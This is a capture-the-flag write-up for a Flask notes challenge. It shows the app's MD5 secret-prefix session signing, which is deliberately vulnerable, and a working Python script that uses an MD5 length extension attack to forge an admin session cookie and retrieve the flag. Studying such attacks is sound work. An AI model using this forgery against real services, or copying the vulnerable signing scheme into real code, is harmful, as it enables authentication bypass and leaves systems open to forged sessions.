# Challenge overview
It's a simple notes website which has one note only visible to users with **role=admin**.

<img width="1855" height="920" alt="image" src="https://github.com/user-attachments/assets/90dfdd60-e988-4015-b472-2f22daebfbfc" />

# Solution
We can download the website's source code in which the most interesting file is **app.py**:
```py
#!/usr/bin/env python3
"""
Lost in Translation - Travel Notes App
A simple app where you can save travel notes from your adventures around the world.
"""

import hashlib
import os
from flask import Flask, request, render_template, make_response, redirect, url_for

app = Flask(__name__)

SECRET = b"secret_change_me"
FLAG = open("/flag.txt","r").read()


def sign_session(data: bytes) -> str:
    """Sign session data with a secret prefix. MD5(SECRET || data)."""
    return hashlib.md5(SECRET + data).hexdigest()


def verify_session(data: bytes, signature: str) -> bool:
    """Verify a session signature."""
    expected = sign_session(data)
    return expected == signature


def parse_session(raw: str):
    """Parse a session string of the form 'key1=val1&key2=val2&...' into a dict."""
    result = {}
    for part in raw.split("&"):
        if "=" in part:
            k, v = part.split("=", 1)
            result[k] = v
    return result


@app.route("/")
def index():
    session_cookie = request.cookies.get("session")
    session_sig = request.cookies.get("sig")

    user = None
    is_admin = False

    if session_cookie and session_sig:
        try:
            raw = bytes.fromhex(session_cookie)
            if verify_session(raw, session_sig):
                data = parse_session(raw.decode("latin-1"))
                user = data.get("user")
                # Admin check: role parameter must equal "admin"
                if data.get("role") == "admin":
                    is_admin = True
        except Exception:
            pass

    return render_template("index.html", user=user, is_admin=is_admin, flag=FLAG)


@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = request.form.get("username", "").strip()
        if not username:
            return redirect(url_for("login"))

        # Username can't be "admin" - we check it here
        if username == "admin":
            return render_template("login.html", error="Sorry, the username 'admin' is reserved.")

        # Build session data. Note: role defaults to 'guest'.
        session_data = f"user={username}&role=guest".encode()
        signature = sign_session(session_data)

        resp = make_response(redirect(url_for("index")))
        # Cookie is hex-encoded for safe transport
        resp.set_cookie("session", session_data.hex())
        resp.set_cookie("sig", signature)
        return resp

    return render_template("login.html")


@app.route("/logout")
def logout():
    resp = make_response(redirect(url_for("index")))
    resp.delete_cookie("session")
    resp.delete_cookie("sig")
    return resp

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)

```

It's a simple Flask website with most of it's code being about authentication. 
This code let's you write into ```session_data = f"user={username}&role=guest".encode()``` which is vulnerability on its own but won't help us get the flag because of this function:
```py
def parse_session(raw: str):
    """Parse a session string of the form 'key1=val1&key2=val2&...' into a dict."""
    result = {}
    for part in raw.split("&"):
        if "=" in part:
            k, v = part.split("=", 1)
            result[k] = v
    return result

```
Now it's obvious that we can only change our **username** with the injection ```admin&role=admin``` and not our role because the last element always overwrites it in the for-loop with ```role=guest```.

We need a way to append ```&role=admin``` to that f-string. Luckily the code has major vulnerability in this funtion:
```py
def sign_session(data: bytes) -> str:
    """Sign session data with a secret prefix. MD5(SECRET || data)."""
    return hashlib.md5(SECRET + data).hexdigest()
```
This function is vulnerable to the **Length Extension Attack**.
Knowing the length of ```SECRET || data``` (which we can easily bruteforce) makes us able to know the padding used in hashing: ```SECRET || data || padding``` . 
We can use this hash as IV (Initialization Vector) for our MD5 hash function in which we can append our own attack data into a new MD5 block (I did it with [Python library HashTools](https://github.com/bacu79/hash-length-extension) :
```
SECRET || data || padding || attack data
```
Then we pass its hash into the website as a signature and raw value **without SECRET** as a cookie. Now the check ```signature == hash(SECRET + raw_value)``` returns True and our injected
suffix creates ```f"user=user&role=guest/padding/&role=admin"``` .

Here is my Python script:
```py
import requests
import HashTools

original_sig = "53db5754a24762a5447d69565cf31bc5"
original_session = "757365723d7573657226726f6c653d6775657374"
URL = "https://lcmtwvnf.web.ctf.uscybergames.com"

original_data = bytes.fromhex(original_session)

for i in range(1, 500):
	print(i)

	append_data = b"&role=admin"
	magic = HashTools.new("md5")
	new_data, new_sig = magic.extension(
	    secret_length=i, original_data=original_data,
	    append_data=append_data, signature=original_sig
	)

	session_cookie = new_data.hex()

	cookies = {"session": session_cookie,
		   "sig": new_sig }

	print(session_cookie)
	print(new_sig)

	res = requests.get(URL, cookies=cookies)
	print(res.text)

	if "SVIUSCG{" in res.text:
		print(res.text)
		break

```

And this is my output with the flag:

<img width="1836" height="993" alt="image" src="https://github.com/user-attachments/assets/f2afed27-8301-4a80-ae77-935418bf9d0e" />
